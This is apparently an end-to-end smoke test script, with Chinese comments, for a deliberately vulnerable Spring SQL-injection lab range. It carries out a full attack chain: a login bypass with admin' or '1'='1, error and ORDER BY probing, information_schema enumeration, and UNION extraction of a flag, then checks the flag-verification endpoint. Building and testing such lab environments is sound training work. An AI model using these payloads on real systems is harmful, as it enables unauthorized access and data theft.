#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 1（sqli-java-spring）端到端冒烟测试。

只依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 未登录访问 /api/assets 返回 401
  3. 正常错误密码登录被拒
  4. 登录 SQL 注入绕过（admin' or '1'='1）成功成为 admin
  5. 正常资产查询 ?id=1
  6. 报错型探测 ?id=1'
  7. 列数探测 ORDER BY 4 / 5
  8. information_schema 枚举 secret_flags 表
  9. UNION 注入读取 flag
 10. /verify 对错误 flag、缺失字段返回 passed=false
 11. /verify 对注入得到的正确 flag 返回 passed=true
 12. 正常分析员账号登录（验证非注入路径也可用）

用法：
  python scripts/smoke_test.py \
      --base-url http://127.0.0.1:8080 \
      --expected-flag "flag{dev_sqli_java_spring_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import http.cookiejar
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from typing import Any


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def make_opener(jar: http.cookiejar.CookieJar, follow_redirects: bool = True) -> urllib.request.OpenerDirector:
    handlers: list[Any] = [urllib.request.HTTPCookieProcessor(jar)]
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers)


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], str, str]:
    """返回 (status, headers, body_text, final_url)，4xx/5xx/3xx 不抛异常。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(opener: urllib.request.OpenerDirector, url: str, payload: dict[str, Any]) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"},
    )


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="sqli-java-spring end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8080", help="靶场实例访问地址")
    parser.add_argument("--expected-flag", default="", help="可选：期望的 flag（调度器注入值）；不填则使用 UNION 注入得到的值做 /verify")
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    c = Checker()

    print(f"=== sqli-java-spring smoke test | base={base} ===")

    # 1. 健康检查
    anon_jar = http.cookiejar.CookieJar()
    anon = make_opener(anon_jar, follow_redirects=False)
    status, _, body, _ = call(anon, "GET", f"{base}/healthz")
    health = json.loads(body) if body.startswith("{") else {}
    c.check("healthz returns 200 UP/UP", status == 200 and health.get("status") == "UP" and health.get("db") == "UP", f"HTTP {status} {body.strip()}")

    # 2. 未登录访问资产接口
    status, _, body, _ = call(anon, "GET", f"{base}/api/assets?id=1")
    c.check("unauthenticated /api/assets is 401", status == 401, f"HTTP {status} {body.strip()}")

    # 3. 正常错误密码登录被拒（查看 302 Location，不跟随）
    form = urllib.parse.urlencode({"username": "analyst", "password": "definitely-wrong"}).encode("utf-8")
    status, headers, _, _ = call(anon, "POST", f"{base}/login", data=form, headers={"Content-Type": "application/x-www-form-urlencoded"})
    location = headers.get("location", "")
    c.check("wrong password form login is rejected", status == 302 and "error=1" in location, f"HTTP {status} Location={location}")

    # 4. 登录 SQL 注入绕过（跟随 302 到 /dashboard，同时保存 Cookie）
    sqli_jar = http.cookiejar.CookieJar()
    sqli = make_opener(sqli_jar, follow_redirects=True)
    form = urllib.parse.urlencode({"username": "admin' or '1'='1", "password": "whatever"}).encode("utf-8")
    status, _, body, final_url = call(sqli, "POST", f"{base}/login", data=form, headers={"Content-Type": "application/x-www-form-urlencoded"})
    c.check(
        "login SQLi bypass lands on /dashboard as admin",
        status == 200 and final_url.rstrip("/").endswith("/dashboard") and "资产查询" in body and "运维资产管理系统" in body and any(cookie.name == "JSESSIONID" for cookie in sqli_jar),
        f"HTTP {status} final_url={final_url} cookies={[cookie.name for cookie in sqli_jar]}",
    )
    c.check(
        "dashboard hides admin hints and SQL debug output",
        all(token not in body for token in ("管理员公告", "secret_flags", "本次实际执行的 SQL", "查看接口原始响应", "原始响应")),
        "no admin notice / table name / SQL echo / raw JSON hint in page",
    )

    status, _, body, _ = call(sqli, "GET", f"{base}/api/me")
    me = json.loads(body)
    c.check("session belongs to admin without password", status == 200 and me.get("username") == "admin" and me.get("role") == "ADMIN", f"HTTP {status} {body.strip()}")

    # 5. 正常资产查询
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?id=1")
    normal = json.loads(body)
    first = (normal.get("data") or [{}])[0]
    c.check(
        "normal asset query ?id=1 works and SQL is concatenated",
        status == 200 and normal.get("count") == 1 and first.get("asset_name") == "核心业务网关" and "WHERE id = 1" in normal.get("query", ""),
        f"HTTP {status} asset={first.get('asset_name')} query={normal.get('query')}",
    )

    # 6. 报错型探测
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": "1'"}))
    err = json.loads(body)
    c.check("error-based probe id=1' leaks SQL syntax error", status == 500 and "SQL syntax" in err.get("detail", ""), f"HTTP {status} detail={err.get('detail', '')[:90]}...")

    # 7. 列数探测
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": "1 ORDER BY 4-- -"}))
    c.check("ORDER BY 4 succeeds (4 columns)", status == 200, f"HTTP {status}")
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": "1 ORDER BY 5-- -"}))
    err5 = json.loads(body)
    c.check("ORDER BY 5 fails -> confirms 4 columns", status == 500 and "order clause" in err5.get("detail", ""), f"HTTP {status} detail={err5.get('detail', '')}")

    # 8. information_schema 枚举
    enum_tables = "-1 UNION SELECT 1,GROUP_CONCAT(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -"
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": enum_tables}))
    tables = json.loads(body).get("data", [{}])[0].get("asset_name", "")
    c.check("information_schema enumerates tables", status == 200 and "secret_flags" in tables, f"HTTP {status} tables={tables}")

    enum_cols = "-1 UNION SELECT 1,GROUP_CONCAT(column_name),3,4 FROM information_schema.columns WHERE table_schema=database() AND table_name='secret_flags'-- -"
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": enum_cols}))
    cols = json.loads(body).get("data", [{}])[0].get("asset_name", "")
    c.check("information_schema enumerates secret_flags columns", status == 200 and "flag" in cols, f"HTTP {status} columns={cols}")

    # 9. UNION 注入读取 flag
    union_payload = "-1 UNION SELECT 1,flag,3,4 FROM secret_flags-- -"
    status, _, body, _ = call(sqli, "GET", f"{base}/api/assets?" + urllib.parse.urlencode({"id": union_payload}))
    union = json.loads(body)
    rows = union.get("data") or []
    extracted = rows[0].get("asset_name", "") if rows else ""
    c.check("UNION injection extracts flag from secret_flags", status == 200 and len(rows) == 1 and extracted != "", f"HTTP {status} flag={extracted}")
    if args.expected_flag:
        c.check("extracted flag equals injected expected flag", extracted == args.expected_flag, f"expected={args.expected_flag} extracted={extracted}")

    # 10. /verify 负例
    status, _, body, _ = json_post(anon, f"{base}/verify", {"flag": "flag{definitely_wrong}"})
    c.check("/verify rejects wrong flag", status == 200 and json.loads(body).get("passed") is False, f"HTTP {status} {body.strip()}")
    status, _, body, _ = json_post(anon, f"{base}/verify", {"not_flag": "x"})
    c.check("/verify treats missing flag as not passed", status == 200 and json.loads(body).get("passed") is False, f"HTTP {status} {body.strip()}")

    # 11. /verify 正例
    status, _, body, _ = json_post(anon, f"{base}/verify", {"flag": extracted})
    c.check("/verify accepts extracted flag", status == 200 and json.loads(body).get("passed") is True, f"HTTP {status} {body.strip()}")

    # 12. 正常分析员账号
    analyst_jar = http.cookiejar.CookieJar()
    analyst = make_opener(analyst_jar, follow_redirects=True)
    status, _, body, _ = json_post(analyst, f"{base}/api/login", {"username": "analyst", "password": "analyst123"})
    login_data = json.loads(body) if body.startswith("{") else {}
    c.check("normal analyst login still works", status == 200 and login_data.get("success") is True and login_data.get("user", {}).get("role") == "ANALYST", f"HTTP {status} {body.strip()}")

    # 13. 退出登录
    status, _, body, final_url = call(sqli, "GET", f"{base}/logout")
    c.check("logout invalidates session", "error=loggedout" in final_url, f"HTTP {status} final_url={final_url}")
    status, _, body, _ = call(sqli, "GET", f"{base}/api/me")
    c.check("session no longer valid after logout", status == 401, f"HTTP {status} {body.strip()}")

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
